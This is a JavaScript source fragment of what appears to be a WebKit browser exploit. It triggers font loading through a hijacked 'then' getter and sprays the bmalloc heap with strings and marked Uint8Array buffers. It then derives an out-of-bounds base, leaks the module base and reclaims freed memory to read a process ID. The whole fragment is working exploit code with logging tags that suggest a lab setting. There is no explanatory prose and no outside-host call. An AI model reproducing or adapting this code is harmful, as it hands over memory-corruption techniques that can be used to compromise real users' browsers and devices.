//#region Trigger
function checkTrigger() {
  const family = 'galberik_2_0_fake_font_trigger';
  const before = thenGetterCalls();
  const face = addFamily(family, null);
  installThenGetter(() => {});
  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
    removeFace(face);
  }
  const getterCalls = thenGetterCalls() - before;
  if (!(getterCalls > 0)) fail('Unable to trigger font loading', { getterCalls });
}
//#endregion
//#region Flow
async function autoCalibrate() {
  const runtime = {
    keysInGetter: TUNING.keysInGetter,
    spray: TUNING.spray,
    finalSpray: TUNING.finalSpray,
    chunk: null,
    oobBase: null,
    moduleBase: null,
    requestAddr: null,
  };
  checkTrigger();
  runStageLeak(runtime);
  stageOob(runtime);
  if (runtime.oobBase === null) fail('Unable to derive OOB base');
  leakModuleBase(runtime);
  logger.info(`Module base: ${toHex(runtime.moduleBase)}`);
  // Allocate marker Uint8Array backings before the OOB string is dropped so
  // they land near the write-round accessors in bmalloc; we will later
  // retarget the hit string's StringImpl to oobBase (ptr_A) and scan from JS.
  const markers = [];
  const markerMap = new Map();
  for (let i = 0; i < 256; i += 1) {
    const a = new Uint8Array(0x1000);
    const mv = 0x534d414c00000000n + BigInt(i);
    new DataView(a.buffer, a.byteOffset, a.byteLength).setBigUint64(0, mv, true);
    markers.push(a);
    markerMap.set(mv, { kind: 'small', idx: i, buf: a });
  }
  for (let i = 0; i < 4; i += 1) {
    const a = new Uint8Array(0x10000);
    const mv = 0x4249473100000000n + BigInt(i);
    new DataView(a.buffer, a.byteOffset, a.byteLength).setBigUint64(0, mv, true);
    markers.push(a);
    markerMap.set(mv, { kind: 'big1', idx: i, buf: a });
  }
  for (let i = 0; i < 2; i += 1) {
    const a = new Uint8Array(0x20000);
    const mv = 0x4249473200000000n + BigInt(i);
    new DataView(a.buffer, a.byteOffset, a.byteLength).setBigUint64(0, mv, true);
    markers.push(a);
    markerMap.set(mv, { kind: 'big2', idx: i, buf: a });
  }
  globalThis.__labBuffers = { markers, markerMap };
  logger.info(`[LAB] oobBase=${toHex(runtime.oobBase)} chunk=${toHex(runtime.chunk)} markers=${markers.length} gc=${typeof globalThis.gc}`);
  const layout = activeLayout();
  const requestAddr = BigInt(runtime.chunk) + BigInt(layout.dataDelta) + BigInt(layout.inlineRequestOffset);
  if (requestAddr <= 0n) fail('Unable to resolve request address: ' + toHex(requestAddr));
  runtime.requestAddr = requestAddr;
  if (!runtime.moduleBase) fail('Unable to locate module base');
  dropStringRefs();
  await gcPressure();
  const spray = stageFinalSpray(runtime);
  if (spray.length !== runtime.finalSpray || !spray.every((item) => item.length === layout.chars)) {
    fail('Unable to prepare final spray', { expected: runtime.finalSpray });
  }
  const family = 'galberik_2_0_fake_font_final';
  const result = runFinalRound(runtime, family);
  if (!result.ok) fail('Unable to reclaim final round', result.diag ?? null);
  let processId = null;
  let hitIndex = -1;
  for (let i = 0; i < spray.length; i += 1) {
    let value = 0n;
    for (let j = 7; j >= 0; j -= 1) {
      value = (value << 8n) | BigInt(spray[i].charCodeAt(layout.objects.r1 + j) & 0xff);
    }
    if (value !== 0n) {
      processId = value;
      hitIndex = i;
      break;
    }
  }
  logger.info(`Process ID: ${processId ?? 'unknown'}`);
  logger.info(`Notification sent: ${NOTIFY_TEXT}`);
  const retained = { runtime, layout, spray, tableSpray: result.spray || [], family, face: result.face || null, hitIndex };
  globalThis.__labState = retained;
  return retained;
}
//#endregion
